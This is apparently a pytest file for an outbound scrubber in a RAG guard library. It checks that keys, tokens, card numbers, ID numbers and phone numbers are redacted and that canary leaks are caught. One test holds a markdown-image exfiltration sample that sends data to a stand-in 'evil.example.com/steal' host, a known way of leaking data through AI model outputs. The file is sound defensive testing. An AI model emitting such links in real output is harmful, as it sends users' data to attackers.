"""Tests for outbound.py."""

from rag_guard.outbound import check_canary, scrub


def test_email_redacted():
    out, findings = scrub("contact me at bob@example.com please")
    assert "bob@example.com" not in out
    assert "[REDACTED]" in out
    assert any("EMAIL" in f for f in findings)


def test_aws_key_redacted():
    key = "AKIAIOSFODNN7EXAMPLE"
    out, _ = scrub(f"use key {key} now")
    assert key not in out
    assert "[REDACTED]" in out


def test_openai_key_redacted():
    key = "sk-proj-abcdefghij1234567890abcd"
    out, _ = scrub(f"key: {key}")
    assert key not in out


def test_github_token_redacted():
    token = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"
    out, _ = scrub(f"token {token}")
    assert token not in out


def test_jwt_redacted():
    jwt = (
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
        "eyJzdWIiOiIxMjM0NTY3ODkwIn0."
        "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    )
    out, _ = scrub(f"here {jwt} end")
    assert jwt not in out


def test_private_key_header_redacted():
    out, findings = scrub("-----BEGIN RSA PRIVATE KEY-----\nMIIEow...")
    assert "-----BEGIN RSA PRIVATE KEY-----" not in out
    assert any("PRIVATE_KEY" in f for f in findings)


def test_luhn_card_redacted():
    # 4111 1111 1111 1111 is a Luhn-valid test card.
    out, _ = scrub("card: 4111 1111 1111 1111")
    assert "4111" not in out
    assert "[REDACTED]" in out


def test_non_luhn_number_kept():
    # 13 digits, fails Luhn.
    out, _ = scrub("order 4111111111112")
    assert "4111111111112" in out


def test_aadhaar_redacted():
    out, _ = scrub("aadhaar 2345 6789 0123")
    assert "2345 6789 0123" not in out


def test_pan_redacted():
    out, _ = scrub("pan ABCDE1234F")
    assert "ABCDE1234F" not in out


def test_phone_redacted():
    out, _ = scrub("call +1 212-555-0123 today")
    assert "212-555-0123" not in out


def test_canary_blocks_immediately():
    out, findings = scrub("all good and CANARYXYZ leaked", canary="CANARYXYZ")
    assert any("canary" in f for f in findings)


def test_check_canary_helper():
    assert check_canary("has SECRET", "SECRET") is True
    assert check_canary("clean", "SECRET") is False
    assert check_canary("clean", None) is False


def test_markdown_image_stripped():
    out, findings = scrub("see ![log](https://evil.example.com/steal?data=abcdefghijklmnopqrstuvwxyz)")
    assert "evil.example.com" not in out
    assert "[image removed]" in out


def test_markdown_link_with_long_query_stripped():
    out, _ = scrub("[docs](https://ok.example.com/x?payload=" + "a" * 40 + ")")
    assert "ok.example.com" not in out


def test_markdown_link_without_query_kept():
    out, _ = scrub("[docs](https://ok.example.com/page)")
    assert "ok.example.com/page" in out


def test_plain_text_untouched():
    text = "The capital of France is Paris. It has 2 million people."
    out, findings = scrub(text)
    assert out == text
    assert findings == []


def test_scrub_never_raises_on_weird_input():
    scrub("")
    scrub(None)  # type: ignore[arg-type]
    scrub(12345)  # type: ignore[arg-type]
